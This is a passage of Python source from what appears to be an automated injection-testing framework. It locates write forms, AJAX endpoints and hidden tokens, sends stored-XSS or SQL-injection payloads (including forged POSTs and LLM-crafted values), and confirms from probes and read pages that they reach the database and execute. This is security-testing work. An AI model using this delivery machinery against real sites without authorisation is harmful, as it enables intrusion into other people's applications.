        validate=_accept_write_page,
        notes=notes,
        prior=prior if prior is not None else prior_facts(notes),
    )
    if not templates:
        stage("I2", False, "no write page was located")
        return [], [], {}, base_url, "PATH_UNREACHABLE"
    template = dict(templates[-1])
    notes["request_template"] = template
    write_location = PageLocation(
        url=str(template["url"]),
        method=str(template["method"]),
        params={
            key: value
            for key, value in {**template["query"], **template["params"]}.items()
            if not has_placeholder(value)
        },
        account=str(template["account"]),
        confidence=90,
        why=str(template["why"]),
        source="model",
    )
    accepted.append(write_location)
    page_url = write_location.url
    notes["write_url"] = page_url
    if write_location is not None:
        notes["write_location"] = write_location.to_dict()
    try:
        page = await call(
            "http_request",
            {
                "method": "GET",
                "url": page_url,
                "params": dict(write_location.params) if write_location else {},
                "account_label": (write_location.account if write_location else ""),
            },
        )
    except ToolCallError as exc:
        stage("I2", False, f"GET failed: {exc}")
        return [], [], {}, page_url, "ENV_ERROR"
    page_status = int(page.get("status", 0))
    # The GET only fetches the page, its form and its tokens. A handler that
    # answers POST only will reject it, and that says nothing about the entry.
    document = parse(str(page.get("body") or "")) if page_status < 400 else parse("")
    base_url = page_url
    discovered = _forms(document, base_url)
    forms = [f for f in discovered if f.method == "post"]
    if not forms:
        # A GET endpoint carries the attack in the query string; the same
        # candidate and delivery machinery applies, only the sender differs.
        forms = [f for f in discovered if f.method == "get"]
        if forms:
            notes["entry_method"] = "GET"
    if not forms and verify_url and verify_url != base_url:
        # A write handler is not always a page: the form that posts to it may
        # live on another page (commonly the page the reader came from). Accept
        # a fallback page only when one of its forms really targets this handler.
        stem = Path(str(raw_slice.get("sinkFile") or "")).stem
        if stem:
            try:
                fallback_page = await call("http_request", {"method": "GET", "url": verify_url})
            except ToolCallError as exc:
                notes["entry_fallback_error"] = str(exc)
            else:
                fallback_document = parse(str(fallback_page.get("body") or ""))
                matched = [
                    item
                    for item in _forms(fallback_document, verify_url)
                    if item.method == "post" and stem in item.action
                ]
                if matched:
                    forms = matched
                    notes["entry_url"] = verify_url
                    notes["entry_fallback"] = stem
                    stage("I2", True, f"write form found on {verify_url} (targets {stem})")
    if not forms:
        # The entry is often not a <form>: an AJAX handler, a link with a query
        # string, an admin-post endpoint mentioned only in source. Build request
        # shapes from the page, its scripts and the source, keep the ones whose
        # names can carry this record, and resolve their hidden tokens.
        html_text = str(page.get("body") or "")
        wanted = set(params)
        shapes = endpoints_from_html(html_text, base_url)
        shapes += endpoints_from_source(text or "", base_url, base_url=base_url)
        picked: list[_Form] = []
        endpoint_notes: list[dict[str, Any]] = []
        page_nonces = nonces_from(html_text, base_url)
        stem = Path(str(raw_slice.get("sinkFile") or "")).stem
        for shape in shapes:
            direct = bool(set(shape.names) & wanted) or bool(stem and stem in shape.url)
            scripted = shape.method.upper() == "POST" and shape.origin in {
                "ajax",
                "script",
                "source",
            }
            if not (direct or scripted):
                continue
            tokens: dict[str, str] = {}
            missing = False
            for source_nonce in list(shape.nonces) or page_nonces:
                token = extract_token(html_text, source_nonce)
                if not token and source_nonce.page_url:
                    try:
                        token_page = await call(
                            "http_request",
                            {"method": "GET", "url": source_nonce.page_url},
                        )
                    except ToolCallError:
                        token = ""
                    else:
                        token = extract_token(
                            str(token_page.get("body") or ""), source_nonce
                        )
                if not token:
                    missing = True
                    break
                tokens[source_nonce.name] = token
            if missing:
                continue
            fields = {name: shape.fields.get(name, "") for name in shape.names}
            for name in sorted(wanted):
                fields.setdefault(name, "")
            fields.update(tokens)
            picked.append(
                _Form(
                    action=shape.url,
                    method=shape.method.lower(),
                    fields=fields,
                    types={name: "text" for name in fields},
                )
            )
            endpoint_notes.append(shape.to_dict())
        if picked:
            forms = picked
            notes["entry_endpoint"] = endpoint_notes
            notes["entry_fallback"] = "endpoint"
            notes["entry_url"] = picked[0].action
            stage("I2", True, f"entry endpoint={picked[0].method} {picked[0].action}")
    column_params: dict[str, str] = {}
    if not forms:
        # No form on the page is not a missing entry: the handler may be a bare
        # script, an AJAX endpoint or a page that only accepts a forged POST.
        # Ship the request the model asked for and let the response decide.
        method = ((write_location.method if write_location else "POST") or "POST").lower()
        model_params = dict(write_location.params) if write_location else {}
        names = list(dict.fromkeys([*model_params, *params]))
        forms = [
            _Form(
                action=page_url,
                method=method,
                fields={name: str(model_params.get(name, "")) for name in names},
                types={name: "text" for name in names},
            )
        ]
        notes["entry_free_request"] = {
            "url": page_url,
            "method": method,
            "fields": names,
        }
        stage("I2", True, f"free request {method.upper()} {page_url} fields={names}")
    # The fields come from the model's request and the page; local code does
    # not guess which parameter carries which column.
    model_fields = (
        list(write_location.params) if write_location and write_location.params else []
    )
    candidates = list(dict.fromkeys([*model_fields, *params]))
    notes["candidates"] = candidates
    stage("I2", True, f"forms={len(forms)} candidate fields={candidates}")


    return forms, candidates, column_params, page_url, ""


async def _stage_i5_5_constraints(
    *,
    kernel: Kernel,
    case_id: str,
    base_url: str,
    target: dict[str, Any],
    tag: str,
    constraint_plan: dict[str, Any] | None,
    notes: dict[str, Any],
    stages: list[StageRecord],
) -> str:
    """I5.5 Constraints: replay the branch conditions the trigger found.

    Returns the failure verdict, or an empty string when every constraint held.
    """

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    # ---- I5.5 database constraints: replay the branch conditions trigger found ----
    constraint_steps = notes.setdefault("constraint_steps", [])
    for constraint in (constraint_plan or {}).get("constraints") or []:
        if not constraint.get("replay_url"):
            continue
        constraint_id = str(constraint.get("constraint_id") or "")
        from tia.dom.constraint_steps import replay as replay_step

        replayed = await replay_step(
            call,
            case_id=case_id,
            step=constraint,
            payload_column=str(target.get("column") or ""),
            tag=tag,
        )
        step_info: dict[str, Any] = {
            "constraint_id": constraint_id,
            "table": constraint.get("table"),
            "column": constraint.get("column"),
            "value": constraint.get("value"),
            "predicate": constraint.get("predicate"),
            "account": constraint.get("account"),
            "replay": replayed,
        }
        constraint_steps.append(step_info)
        if not replayed.get("confirmed"):
            stage(
                "I5.5",
                False,
                f"CONSTRAINT_REPLAY_FAILED {constraint.get('table')}.{constraint.get('column')}",
            )
            return "CONSTRAINT_REPLAY_FAILED"
        stage(
            "I5.5",
            True,
            f"{constraint.get('table')}.{constraint.get('column')} = {constraint.get('value')}",
        )

    return ""


async def _stage_i6_accept(
    *,
    kernel: Kernel,
    case_id: str,
    target: dict[str, Any],
    tag: str,
    payload: str,
    form: _Form,
    flow: dict[str, Any] | None,
    raw_slice: dict[str, Any],
    verify_url: str | None,
    verify_entry: dict[str, Any] | None,
    verify_values: dict[str, str] | None,
    submitted: dict[str, Any],
    delivery: Delivery | None,
    read_file: str,
    read_line: int,
    sink_class: Any,
    constraints: dict[str, Any],
    text: str,
    notes: dict[str, Any],
    stages: list[StageRecord],
) -> str:
    """I6 Tri-state acceptance: in DB, on the read page, executable.

    Returns the inject verdict; the tri-state facts land in notes.
    """

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    # ---- I6 tri-state acceptance: in DB / on page / executable ----
    # tag_in_db is read from the write-point probe that I5 already ran: the
    # probe saw the statement and its values, and the tag was in them.  No
    # local SQL is issued here.
    in_db = _tag_in_write_evidence(notes, tag) or _tag_in_sent_request(notes, tag)
    notes["tag_in_db"] = in_db
    stage("I6", in_db, f"tag_in_db={in_db} (from the write probe)")

    # The read-side sink class decides the acceptance channel.  A SQL injection
    # read page proves itself through the database probe, not through markup.
    flow_class = str((flow or {}).get("sink_class") or "")
    read_class = sink_class_for(flow_class or str(raw_slice.get("kind") or "Xss"))
    found_values: dict[str, str] = {}
    found_method = ""
    read_channel = read_class.observation_channel()
    sql_outcome = None
    verify: dict[str, Any] | None = None
    if read_channel == "sql_probe" and verify_url:
        sql_entry = verify_entry or {}
        sql_method = str(sql_entry.get("method") or "POST").upper()
        sql_fields = [
            str(item.get("name"))
            for item in sql_entry.get("fields") or []
            if isinstance(item, dict) and item.get("name")
        ]
        seeds: list[dict[str, str]] = []
        if verify_values:
            seed: dict[str, str] = {}
            for name, value in verify_values.items():
                token = str(value or "")
                seed[str(name)] = tag if (len(token) == 4 and token.isalnum()) else token
            if seed:
                seeds.append(seed)
        for name in sql_fields:
            single = {name: tag}
            if single not in seeds:
                seeds.append(single)
        if sql_fields:
            combined = {name: tag for name in sql_fields}
            if combined not in seeds:
                seeds.append(combined)
        sql_attempts: list[dict[str, Any]] = []
        read_armed = False
        if read_file and read_line:
            with contextlib.suppress(ToolCallError):
                await call(
                    "probe_arm",
                    {
                        "case_id": case_id,
                        "targets": [{"file": read_file, "line": read_line}],
                        "output": f"inject-sqlread-{tag}.json",
                    },
                )
                read_armed = True
        try:
            for values in seeds[:VERIFY_ATTEMPTS]:
                arguments: dict[str, Any] = {
                    "case_id": case_id,
                    "url": verify_url,
                    "method": sql_method,
                }
                if sql_method == "POST":
                    arguments["body"] = urlencode(values)
                    arguments["headers"] = {"Content-Type": "application/x-www-form-urlencoded"}
                else:
                    arguments["params"] = values
                try:
                    run = await call("probe_run", arguments)
                except ToolCallError as exc:
                    sql_attempts.append({"values": values, "error": exc.code.value})
                    continue
                queries = run.get("queries") or []
                statements = [
                    str(item.get("sql") or "") for item in queries if isinstance(item, dict)
                ]
                marker_seen = any(tag in statement for statement in statements)
                sql_observation = Observation(
                    channel="sql_probe",
                    request={"url": verify_url, "method": sql_method, "values": values},
                    payload=tag,
                    marker_seen=marker_seen,
                    facts={
                        "sql_probe": {
                            "executed": bool(queries),
                            "error": str(run.get("error") or ""),
                            "statements": statements[:3],
                        }
                    },
                )
                outcome = read_class.accept(sql_observation, "sql_probe")
                sql_outcome = outcome
                sql_attempts.append(
                    {
                        "values": values,
                        "marker_seen": marker_seen,
                        "executed": bool(queries),
                        "level": outcome.level,
                        "statements": statements[:2],
                    }
                )
                if outcome.confirmed:
                    break
        finally:
            if read_armed:
                with contextlib.suppress(ToolCallError):
                    await call("probe_disarm", {"case_id": case_id})
        notes["verify_attempts"] = sql_attempts
        notes["verify_on"] = "sql_probe"
        if sql_outcome is not None:
            notes["sql_probe_verdict"] = sql_outcome.level
        sql_confirmed = bool(sql_outcome is not None and sql_outcome.confirmed)
        verify = {
            "found": sql_confirmed,
            "best": {"executable": sql_confirmed, "context_kind": "sql_probe"},
            "channel": "sql_probe",
        }
        stage("I6", sql_confirmed, f"sql_probe attempts={len(sql_attempts)}")

    # Second-order XSS: the write entry and the read page differ. Fetch the read
    # page with its own entry parameters before classifying the tag context.
    verify_content_type = "text/html"
    submitted_http = submitted.get("http") or {}
    same_page_html = str(submitted_http.get("html") or "")
    same_page_is_sink = not verify_url or verify_url == form.action
    if read_channel != "sql_probe" and same_page_is_sink and same_page_html and tag in same_page_html:
        # The write page already rendered the tag: one arm, one request covered both
        # the write target and the read target.
        verify = await call(
            "verify_tag",
            {
                "tag": tag,
                "payload": payload,
                "html": same_page_html,
                "content_type": str(submitted_http.get("content_type") or "text/html"),
            },
        )
        notes["verify_on"] = "probe_page"
        notes["verify_attempts"] = [{"values": dict(delivery.plan.values) if delivery is not None and delivery.plan else {}, "source": "probe_page",
                                     "found": bool(verify.get("found"))}]
    elif read_channel != "sql_probe" and verify_url and verify_url != form.action:
        entry_method = str((verify_entry or {}).get("method") or "GET").upper()
        entry_spec = [entry_field(item) for item in (verify_entry or {}).get("fields") or []]
        read_forms: list[PageForm] = []
        read_html = ""
        try:
            read_page = await call("http_request", {"method": "GET", "url": verify_url})
            read_html = str(read_page.get("body") or "")
            read_forms = forms_from_document(parse(read_html), verify_url)
            notes["read_forms"] = [
                {"action": form.action, "method": form.method, "fields": sorted(field.name for field in form.fields)}
                for form in read_forms
            ]
        except ToolCallError as exc:
            notes["read_page_error"] = str(
                exc.envelope.error.message if exc.envelope.error else exc
            )
        # The read page's parameters come from the request the trigger proved,
        # never from this agent's own guess work: the payload is not part of the
        # read request and the tag is destroyed once this attempt is judged.
        # The read page is opened as it is. The payload belongs to the write
        # request, never to the read request: seeding the tag into a read
        # parameter makes the page echo our own query string and look as if
        # the row had been rendered. Only parameters the trigger actually used
        # to observe the read path are replayed.
        local_values: list[dict[str, str]] = [{}]
        if verify_values:
            seeded: dict[str, str] = {}
            for name, value in verify_values.items():
                if value not in (None, ""):
                    seeded[str(name)] = str(value)
            if seeded and seeded not in local_values:
                local_values.append(seeded)
        attempt_values = local_values
        verify = None
        attempts: list[dict[str, Any]] = []
        read_armed = False
        read_targets: list[dict[str, Any]] = []
        if read_file and read_line:
            read_targets.append({"file": read_file, "line": read_line})
        for node in (raw_slice.get("nodes") or [])[:4]:
            if isinstance(node, dict) and node.get("file") and node.get("line"):
                item = {"file": str(node["file"]), "line": int(node["line"])}
                if item not in read_targets:
                    read_targets.append(item)
        for extra in notes.get("read_probe_targets") or []:
            if isinstance(extra, dict) and extra.get("file") and extra not in read_targets:
                read_targets.append(
                    {"file": str(extra["file"]), "line": int(extra.get("line") or 0)}
                )
        if read_targets:
            with contextlib.suppress(ToolCallError):
                await call(
                    "probe_arm",
                    {
                        "case_id": case_id,
                        "targets": read_targets,
                        "output": f"inject-read-{tag}.json",
                    },
                )
                read_armed = True
        queue: list[dict[str, str]] = [dict(seed) for seed in attempt_values]
        used_plans = 0
        observation = ""
        index = 0
        while index < len(queue) and len(attempts) < VERIFY_ATTEMPTS + 1:
            values = queue[index]
            index += 1
            attempt_html: str | None = None
            try:
                fetched: dict[str, Any] | None = None
                if read_armed:
                    try:
                        probe_page = await call(
                            "probe_run",
                            {
                                "case_id": case_id,
                                "url": verify_url,
                                "method": entry_method,
                                "params": values if entry_method == "GET" else {},
                                "body": urlencode(values) if entry_method == "POST" else None,
                                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                                "capture_html": True,
                            },
                        )
                        fetched = dict(probe_page.get("http") or {})
                        notes.setdefault("read_probe", []).append(probe_page.get("by_target"))
                        # Keep the one request I6 made, with its probe output, so
                        # I0.5 reads the failure as it happened instead of asking
                        # the page again.
                        queries = probe_page.get("queries") or []
                        notes["i6_probe"] = {
                            "url": verify_url,
                            "method": entry_method,
                            "params": dict(values),
                            "status": fetched.get("status"),
                            "queries": queries,
                            "by_target": probe_page.get("by_target"),
                            "tag_rows": payload_rows(all_rows(queries), tag),
                        }
                    except ToolCallError as exc:
                        notes.setdefault("read_probe_errors", []).append(
                            {"values": dict(values), "error": str(exc)}
                        )
                        read_armed = False
                if fetched is None:
                    if entry_method == "GET":
                        fetched = await call(
                            "http_request", {"method": "GET", "url": verify_url, "params": values}
                        )
                    else:
                        fetched = await call(
                            "http_request",
                            {
                                "method": "POST",
                                "url": verify_url,
                                "body": urlencode(values),
                                "headers": {"Content-Type": "application/x-www-form-urlencoded"},
                            },
                        )
                attempt_html = str(fetched.get("html") or fetched.get("body") or "")
                verify_content_type = str(fetched.get("content_type") or "text/html")
                status = fetched.get("status")
            except ToolCallError as exc:
                attempts.append({"values": values, "error": str(exc)})
                observation = str(exc)
                if used_plans < 1:
                    used_plans += 1
                    again = await plan_request(
                        client=LlmClient.from_env(),
                        goal=(
                            "open this page so the row that carries the tag is selected and rendered"
                        ),
                        page_url=verify_url,
                        forms=read_forms
                        or [
                            PageForm(
                                action=verify_url,
                                method=entry_method.lower(),
                                fields=[
                                    FormField(
                                        name=item.name,
                                        type="numeric" if item.numeric else "text",
                                    )
                                    for item in entry_spec
                                ],
                            )
                        ],
                        html=read_html,
                        source_text=str(notes.get("read_sink_code") or text),
                        payload="",
                        tag="",
                        observation=observation,
                        hint=(
                            "the row was just written; choose the navigation parameters "
                            "that make this page select and render rows, never a payload"
                        ),
                        fallback_fields=queue[0] if queue else {},
                        fallback_method=entry_method,
                    )
                    if again is not None and again.source == "rejected":
                        notes["read_request_plan_rejection"] = again.rejection
                        observation = f"local validator rejected the plan: {again.rejection}"
                    elif again is not None and again.source == "llm" and again.values:
                        notes["read_request_plan"] = again.to_dict()
                        queue.append(dict(again.values))
                continue
            this_verify = await call(
                "verify_tag", {"tag": tag, "payload": payload, "html": attempt_html,
                               "content_type": verify_content_type}
            )
            attempts.append(
                {
                    "values": values,
                    "request": {"url": verify_url, "method": entry_method},
                    "status": status,
                    "found": bool(this_verify.get("found")),
                    "shape": notes.get("payload_shape"),
                    "executable": bool((this_verify.get("best") or {}).get("executable")),
                    "context_kind": (this_verify.get("best") or {}).get("context_kind"),
                }
            )
            if verify is None or (this_verify.get("found") and not bool(verify.get("found"))):
                verify = this_verify
            if tag and tag in attempt_html:
                snapshot = echo_snapshot(attempt_html, tag)
                if snapshot:
                    notes.setdefault("read_snapshots", []).append(
                        {"values": dict(values), "snapshot": snapshot}
                    )
            if this_verify.get("found"):
                found_values = dict(values)
                found_method = entry_method
                break
            lowered = attempt_html.lower()
            snippet = ""
            for keyword in ("error", "fatal", "warning", "invalid", "required", "not found"):
                position = lowered.find(keyword)
                if position >= 0:
                    snippet = " ".join(
                        attempt_html[max(0, position - 60): position + 140].split()
                    )
                    break
            observation = f"HTTP {status}; the case tag is absent from the response"
            if snippet:
                observation += f"; page text: {snippet}"
            if used_plans < 1 and index >= len(queue):
                used_plans += 1
                again = await plan_request(
                    client=LlmClient.from_env(),
                    goal="open this page so the row that carries the tag is selected and rendered",
                    page_url=verify_url,
                    forms=read_forms
                    or [
                        PageForm(
                            action=verify_url,
                            method=entry_method.lower(),
                            fields=[
                                FormField(
                                    name=item.name,
                                    type="numeric" if item.numeric else "text",
                                )
                                for item in entry_spec
                            ],
                        )
                    ],
                    html=read_html,
                    source_text=str(notes.get("read_sink_code") or text),
                    payload="",
                    tag="",
                    observation=observation,
                    hint="the row was written but this request did not show it",
                    fallback_fields=values,
                    fallback_method=entry_method,
                )
                if again is not None and again.source == "rejected":
                    notes["read_request_plan_rejection"] = again.rejection
                    observation = f"local validator rejected the plan: {again.rejection}"
                elif again is not None and again.source == "llm" and again.values:
                    notes["read_request_plan"] = again.to_dict()
                    queue.append(dict(again.values))
        if read_armed:
            with contextlib.suppress(ToolCallError):
                await call("probe_disarm", {"case_id": case_id})
        notes["verify_attempts"] = attempts
        stage("I6", verify is not None, f"read page {verify_url} attempts={len(attempts)}")
        if verify is None:
            verify = await call("verify_tag", {"tag": tag, "payload": payload, "url": verify_url or form.action})
        notes["verify_on"] = "read_page"
    elif read_channel != "sql_probe":
        try:
            verify = await call("verify_tag", {"tag": tag, "payload": payload, "url": form.action})
            notes["verify_on"] = "url"
        except ToolCallError as exc:
            notes["verify_error"] = str(exc)
            verify = None
    found = bool(verify.get("found") if verify else False)
    best = (verify or {}).get("best") or {}
    executable = bool(best.get("executable"))
    notes.update({"tag_in_page": found, "executable": executable, "context_kind": best.get("context_kind")})
    stage("I6", found, f"tag_in_page={found} executable={executable} kind={best.get('context_kind')}")

    if found and verify is not None and read_channel != "sql_probe":
        try:
            if notes.get("verify_on") == "probe_page":
                page_values = (
                    dict(delivery.plan.values)
                    if delivery is not None and delivery.plan
                    else {}
                )
                method, target_url, fields = "POST", form.action, page_values
            else:
                method = str(found_method or (verify_entry or {}).get("method") or "POST").upper()
                target_url = verify_url or form.action
                fields = dict(found_values)
            confirmed = await call(
                "verify_tag",
                {
                    "url": target_url,
                    "tag": tag,
                    "payload": payload,
                    "execute": True,
                    "execute_method": method,
                    "execute_fields": fields,
                },
            )
            execution = confirmed.get("execution")
            if isinstance(verify, dict):
                verify["execution"] = execution
            notes["execution"] = execution
        except ToolCallError:
            notes["execution"] = None

    if sql_outcome is not None:
        outcome = sql_outcome
    else:
        outcome = sink_class.accept(
            Observation(
                channel="inject",
                marker_seen=found,
                facts={
                    "tag_in_db": in_db,
                    "tag_in_page": found,
                    "executable": executable,
                    "execution": notes.get("execution"),
                },
            ),
            context=str(constraints.get("context_kind") or ""),
        )
    verdict = inject_verdict(outcome)
    notes["explanation"] = outcome.reason
    if verdict == "WRITTEN_NOT_VISIBLE" and isinstance(notes.get("request_template"), dict):
        # The row went in but the page does not show it.  Send the same request
        # with a benign tag: if the page shows that tag, the write and read
        # paths work and only the payload is at fault.
        await _canary_request(
            kernel=kernel,
            case_id=case_id,
            template=notes["request_template"],
            target={
                "file": str(raw_slice.get("sinkFile") or ""),
                "line": int(raw_slice.get("sinkLine") or 0),
            },
            notes=notes,
            read_url=str(verify_url or target.get("url") or ""),
            mode="hidden",
        )
    return verdict


async def _canary_request(
    *,
    kernel: Kernel,
    case_id: str,
    template: dict[str, Any],
    target: dict[str, Any],
    notes: dict[str, Any],
    read_url: str = "",
    mode: str = "reject",
) -> None:
    """Send the same request with a random tag instead of the payload.

    The answer separates the two failures: a request that carries a benign
    value and still fails is a request problem; one that goes through means the
    payload is what the application rejects.
    """

    if notes.get("canary"):
        return
    try:
        request_template = parse_template(template, base_url=str(template.get("url") or ""))
    except TemplateError as exc:
        notes["canary"] = {"mode": mode, "says": "unknown", "error": str(exc)}
        return
    canary_tag = roll_tag()
    try:
        sent = await send_request(
            kernel,
            request_template,
            payload=canary_tag,
            target=target,
            case_id=case_id,
        )
    except Exception as exc:  # noqa: BLE001 - the canary is evidence, not a gate
        notes["canary"] = {"mode": mode, "says": "unknown", "error": f"{type(exc).__name__}: {exc}"}
        return
    tag = str(sent.get("tag") or canary_tag)
    response = sent.get("response") or {}
    status = response.get("status")
    executed = bool(sent.get("executed"))
    found_page: bool | None = None
    if mode == "hidden" and read_url:
        try:
            verified = await kernel.call(
                "verify_tag", {"url": read_url, "tag": tag, "execute": False}
            )
        except Exception:  # noqa: BLE001 - missing page proof leaves the answer to I0.5
            found_page = None
        else:
            found_page = bool((verified or {}).get("found"))
    if mode == "hidden":
        says = "payload" if found_page else ("prerequisite" if found_page is False else "unknown")
        target_stage = "I3" if says == "payload" else "I0.5"
    else:
        ok = isinstance(status, int) and status < 400 and (executed or bool(sent.get("queries")))
        says = "payload" if ok else "request"
        target_stage = "I3" if ok else "I2"
    notes["canary"] = {
        "mode": mode,
        "tag": tag,
        "status": status,
        "executed": executed,
        "found_on_page": found_page,
        "says": says,
        "target_stage": target_stage,
        "request": sent.get("request"),
    }


async def _retry_with_a_new_value(
    *,
    kernel: Kernel,
    case_id: str,
    template_raw: dict[str, Any],
    template: RequestTemplate,
    payload: str,
    evidence: dict[str, Any],
    submitted: dict[str, Any],
    target: dict[str, Any],
    sink_file: str,
    sink_line: int,
    text: str,
    notes: dict[str, Any],
    stages: list[StageRecord],
) -> tuple[Delivery | None, dict[str, Any], str]:
    """I5 fallback: the request reached the app but the write point stayed cold.

    The value may be rejected by the sink's own syntax (a command that needs a
    flag, a string that must unserialize) before any SQL runs.  Hand the raw
    facts to I3 once: it sees the request, the response and the sink source, so
    a bad value is not mistaken for a bad request.
    """
    model = LlmClient.from_env()
    if model is None:
        return None, {}, ""
    response = evidence.get("response") or {}
    accepted: list[str] = []

    def validate(reply: dict[str, Any]) -> tuple[bool, str]:
        value = str(reply.get("payload") or "")
        if not value.strip():
            return False, "payload is required"
        if TAG_SLOT in value:
            return False, "do not write a tag; the framework appends its own"
        accepted.append(value)
        return True, ""

    context = [
        "the request was sent and the application answered, but the write point never ran",
        "request: " + json.dumps(submitted, ensure_ascii=False),
        "response status: " + str(response.get("status") or ""),
        "response excerpt: " + str(response.get("body") or "")[:600],
        "write point error: " + str(evidence.get("error") or "(no statement)"),
        "value the last round sent: " + payload,
        "source around the sink:",
        text[:3000],
    ]
    await run_investigation(
        model,
        kernel.call,
        agent="inject",
        stage="I5 rebuild value",
        task=(
            "The request above reached the application but the write point did not "
            "run. Craft one value for the payload field that the sink accepts, "
            "using the request, the response excerpt and the source. Answer with "
            "the value only."
        ),
        context=chr(10).join(context),
        tools=["source_read", "source_grep", "context_classify", "filter_analyze", "http_request"],
        submit_schema='{"payload": "<value to submit>"}',
        validate=validate,
        notes=notes,
    )
    if not accepted:
        stages.append(StageRecord("I5", False, "I3 found no value for the sink"))
        return None, {}, ""
    value = accepted[-1]
    sent = await send_request(
        kernel,
        template,
        payload=value,
        target={"file": sink_file, "line": sink_line},
        case_id=case_id,
        notes=notes,
    )
    method = str(sent.get("method") or "POST")
    url = str(sent.get("url") or "")
    query = dict(sent.get("values_query") or {})
    body = dict(sent.get("values_params") or {})
    if query:
        url = url + ("&" if "?" in url else "?") + urlencode(query)
    request: dict[str, Any] = {"method": method, "url": url}
    if method == "POST" and body:
        request["body"] = urlencode(body)
        request["headers"] = {"Content-Type": "application/x-www-form-urlencoded"}
    account = str(sent.get("account") or "")
    if account:
        request["account_label"] = account
    second = await _run_constraint_action(
        kernel,
        case_id=case_id,
        point={"file": sink_file, "line": sink_line},
        request=request,
        notes=notes,
    )
    tag = str(sent.get("tag") or "")
    marked = str(sent.get("payload") or value)
    notes.setdefault("attempt_tags", []).append(tag)
    notes["i5_value_rebuild"] = {
        "sent": value,
        "status": (second.get("response") or {}).get("status"),
        "executed": bool(second.get("executed")),
        "error": second.get("error") or "",
    }
    if not second.get("executed"):
        stages.append(StageRecord("I5", False, "I3 rebuilt the value; the write point still did not run"))
        return None, {}, ""
    plan = PlannedRequest(
        url=url,
        method=method,
        values={**query, **body},
        payload_field=str(sent.get("field") or ""),
        source="template",
        reason="I5 rebuilt the value",
    )
    attempt = DeliveryAttempt(
        round=2,
        method=method,
        url=url,
        values={**query, **body},
        payload=marked,
        tag=tag,
        status=(second.get("response") or {}).get("status"),
        content_type=str((second.get("response") or {}).get("content_type") or ""),
        html=str((second.get("response") or {}).get("body") or ""),
        probe_hit=True,
        plan_source="template",
        account=account,
    )
    stages.append(StageRecord("I5", True, "I3 rebuilt the value and the write point ran"))
    notes["payload"] = marked
    submitted.update({"values": {**query, **body}, "method": method, "url": url, "account": account})
    return Delivery(plan=plan, attempts=[attempt], tag=tag), submitted, marked


async def _stage_i5_deliver(
    *,
    kernel: Kernel,
    case_id: str,
    base_url: str,
    target: dict[str, Any],
    tag: str,
    payload: str,
    form: _Form,
    forms: list[_Form],
    field_name: str,
    source: dict[str, Any],
    sink_file: str,
    sink_line: int,
    read_file: str,
    read_line: int,
    verify_url: str | None,
    text: str,
    schema_text: str,
    widths: dict[str, int | None],
    column_limits: dict[str, str],
    feedback: str,
    copy_only: bool,
    copy_paths: list[dict[str, Any]] | None,
    chain_only: bool,
    chain_steps: list[dict[str, Any]] | None,
    state: dict[str, Any],
    notes: dict[str, Any],
    stages: list[StageRecord],
) -> tuple[Delivery | None, dict[str, Any], str, str]:
    """I5 Delivery: send the payload through the application's own form.

    Returns (delivery, submitted, payload, failed_verdict).
    """

    def stage(name: str, ok: bool, note: str) -> None:
        stages.append(StageRecord(stage=name, ok=ok, note=note))

    async def call(
        tool: str, arguments: dict[str, Any], **kwargs: Any
    ) -> dict[str, Any]:
        data = await kernel.call(tool, arguments, **kwargs)
        return data if isinstance(data, dict) else {}

    template_raw = notes.get("request_template")
    if (
        isinstance(template_raw, dict)
        and not feedback
        and not copy_only
        and not chain_only
    ):
        try:
            request_template = parse_template(template_raw, base_url=base_url)
        except TemplateError as exc:
            stage("I5", False, str(exc))
            return None, {}, payload, "ENV_ERROR"
        sent = await send_request(
            kernel,
            request_template,
            payload=payload,
            target={"file": sink_file, "line": sink_line},
            case_id=case_id,
            notes=notes,
        )
        if sent.get("tokens_added"):
            notes["tokens_refreshed"] = sent["tokens_added"]
        attempt_tag = str(sent.get("tag") or "")
        marked = str(sent.get("payload") or "")
        field = str(sent.get("field") or "")
        method = str(sent.get("method") or "POST")
        url = str(sent.get("url") or "")
        account = str(sent.get("account") or "")
        tagged_query = dict(sent.get("values_query") or {})
        tagged_body = dict(sent.get("values_params") or {})
        if not field:
            stage("I5", False, "the request template has no payload placeholder")
            return None, {}, marked, "ENV_ERROR"
        evidence = sent
        if tagged_query:
            url = url + ("&" if "?" in url else "?") + urlencode(tagged_query)
        request: dict[str, Any] = {"method": method, "url": url}
        if method == "POST" and tagged_body:
            request["body"] = urlencode(tagged_body)
            request["headers"] = {
                "Content-Type": "application/x-www-form-urlencoded"
            }
        if account:
            request["account_label"] = account
        evidence = await _run_constraint_action(
            kernel,
            case_id=case_id,
            point={"file": sink_file, "line": sink_line},
            request=request,
            notes=notes,
        )
        notes.setdefault("attempt_tags", []).append(attempt_tag)
        response = evidence.get("response") or {}
        writes = [q for q in (evidence.get("queries") or []) if q.get("write")]
        if writes:
            notes["payload_write_sql"] = [
                {
                    "sql": q.get("sql"),
                    "last_insert_id": q.get("last_insert_id"),
                    "affected_rows": q.get("affected_rows"),
                    "write": q.get("write"),
                }
                for q in writes
            ]
        carried_rows: list[dict[str, Any]] = []
        for query in evidence.get("queries") or []:
            write = query.get("write") or {}
            columns = write.get("columns") or []
            for row in rows_as_dicts(columns, write.get("rows") or []):
                if any(attempt_tag in str(value) for value in row.values()):
                    carried_rows.append(
                        {
                            "sql": query.get("sql"),
                            "columns": columns,
                            "row": row,
                            "last_insert_id": query.get("last_insert_id"),
                            "affected_rows": query.get("affected_rows"),
                        }
                    )
        notes["i5_write_probe"] = {
            "target": {"file": sink_file, "line": sink_line},
            "tag": attempt_tag,
            "executed": bool(evidence.get("executed")),
            "error": evidence.get("error") or "",
            "queries": evidence.get("queries") or [],
            "tag_rows": carried_rows,
        }
        plan = PlannedRequest(
            url=url,
            method=method,
            values={**tagged_query, **tagged_body},
            payload_field=field,
            source="template",
            reason="I2 named this request",
        )
        attempt = DeliveryAttempt(
            round=1,
            method=method,
            url=url,
            values={**tagged_query, **tagged_body},
            payload=marked,
            tag=attempt_tag,
            status=response.get("status"),
